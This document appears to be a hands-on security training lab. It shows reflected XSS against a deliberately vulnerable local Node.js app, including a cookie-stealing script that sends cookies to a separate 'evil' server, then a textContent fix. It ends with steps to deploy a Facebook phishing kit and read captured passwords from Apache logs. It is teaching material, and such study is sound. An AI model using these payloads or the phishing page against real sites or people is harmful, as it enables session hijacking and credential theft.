# Lab 02

## Instructions to Perform this Lab

## Problem Statement 1

1. Deploy a NodeJS based application on the provided server.


Step 1

Clone this repository

```
https://github.com/Opstree-Learning/xss.git
```

[[images/lab2/1.png]]

Execute npm install

```
cd xss
npm install
```

[[images/lab2/2.png]]

Start the nodejs application

```
node server.js
```

[[images/lab2/3.png]]

Check the web page localhost:3000


[[images/lab2/4.png]]


Step 2

Let's start to explore XSS vulnerability

```
Cross-Site Scripting (XSS) attacks are a type of injection, in which malicious scripts are injected into otherwise benign and trusted web sites. XSS attacks occur when an attacker uses a web application to send malicious code, generally in the form of a browser side script, to a different end user.
```

Now first open developer options in chrome

Press F12 and select console

[[images/lab2/5.png]]

Now we will try to run java script on following web page

```
encodeURIComponent('<img src="does-not-exist" onerror="alert(\'hi!\')">');
```

This will pop up alert with hi

copy it and paste it to chrome console and get the encodeduri.

[[images/lab2/6.png]]

Now add this to search query.

It will look like this.

```
http://localhost:3000/?q=%3Cimg%20src%3D%22does-not-exist%22%20onerror%3D%22alert(%27hi%27)%22%3E
```

Paste this in browser and you can see the alert box saying hi.

[[images/lab2/7.png]]


Now go on Application in Developer Mode and Under storage select cookies.

[[images/lab2/8.png]]

Their you can see the current cookie. Let's see if we can get this.

```
<img src="does-not-exist" onerror="alert(document.cookie)">
```
Add this to chrome console and get the encoded uri which we can add in url.

[[images/lab2/9.png]]


Encode the above  and use it as the search query

```
http://localhost:3000/?q=%3Cimg%20src%3D%22does-not-exist%22%20onerror%3D%22alert(document.cookie)%22%3E
```

[[images/lab2/10.png]]


If successful, you should see the contents of the session cookie printed in an alert pop-up.


Step 3:

Start the eveil nodejs application

```
node evil-server.js
```

[[images/lab2/11.png]]

```
var img = document.createElement('img');
img.src = 'http://localhost:3001/cookie?data=' + document.cookie;
document.querySelector('body').appendChild(img);
```

We will run this javacript

Add this javascript to console.

[[images/lab2/15.png]]

and copy the html link in chrome

[[images/lab2/12.png]]

Check the terminal window of the evil server. Can you see the contents of the session cookie?


[[images/lab2/16.png]]


## Problem Statement 2

2. Remediate the application for the XSS prevention.

Step 1:

Open file from xss directory public/index.html

At line 46 you can see a function showQueryAndResults.

```
function showQueryAndResults(q, results) {

	var resultsEl = document.querySelector('#results');
	var html = '';

	html += '<p>Your search query:</p>';
	html += '<pre>' + q + '</pre>';
	html += '<ul>';

	for (var index = 0; index < results.length; index++) {
		html += '<li>' + results[index] + '</li>';
	}

	html += '</ul>';

	resultsEl.innerHTML = html;
}
```

This function is taking the search query (q) and inserting it as HTML into the <div id="results"></div> element. And since HTML allows JavaScript to be run inline via a number of different attributes, this provides a nice opportunity for XSS.

There are a number of techniques we can use to prevent this particular XSS vulnerability.

We can change our application/website code to treat user input (the q parameter) strictly as text content

So let's replace the function with new funciton which takes user input strictly as text content.

```
function showQueryAndResults(q, results) {

	var resultsEl = document.querySelector('#results');
	var html = '';

	html += '<p>Your search query:</p>';
	html += '<pre></pre>';
	html += '<ul>';

	for (var index = 0; index < results.length; index++) {
		html += '<li>' + results[index] + '</li>';
	}

	html += '</ul>';

	resultsEl.innerHTML = html;

	var queryTextEl = document.querySelector('#results pre');
	queryTextEl.textContent = q;
}
```

[[images/lab2/18.png]]


Step 2

And let's again our node js application.


```
node server.js
```

[[images/lab2/3.png]]

Now iterate the steps again.

Let's check if we can get the alert pop up.

```
http://localhost:3000/?q=%3Cimg%20src%3D%22does-not-exist%22%20onerror%3D%22alert(%27hi%27)%22%3E
```

Paste this in browser and you can see. It is taking onerror(alert) as text and won't show you alert box.

[[images/lab2/20.png]]



Let's see if we can get the cookie id 

```
http://localhost:3000/?q=%3Cimg%20src%3D%22does-not-exist%22%20onerror%3D%22alert(document.cookie)%22%3E
```

[[images/lab2/21.png]]


## Problem Statement 3

Deploy to the phishing page for Facebook and try to capture some usernames and passwords.

Step 1

Clone the code which will be used.

Execute

```
git clone https://github.com/SheehabMuhammad/fb-phishing.git
```

[[images/lab2/25.png]]

Now we need to install apache2 and php

To install execute following commands

```
sudo apt-get install apache2
sudo apt-get install php
```

[[images/lab2/26.png]]


[[images/lab2/27.png]]


```
sudo apt-get install apache2
sudo apt-get install php
```

We need to check if apache is in running state.

```
sudo systemctl status apache2
```

[[images/lab2/28.png]]

Now copy the content of cloned repository into /var/www/html


```
cd fb-phishing/
sudo cp -r * /var/www/html/

```
[[images/lab2/29.png]]


In chrome open 

```
http://localhost/index.php
```

You can see a facebook like web page.

[[images/lab2/22.png]]

Add your username and password 
or any dummy value.

[[images/lab2/24.png]]

Now all your added data is stored in access logs.

```
cd /var/log/apache2
cat access.log
```

[[images/lab2/23.png]]
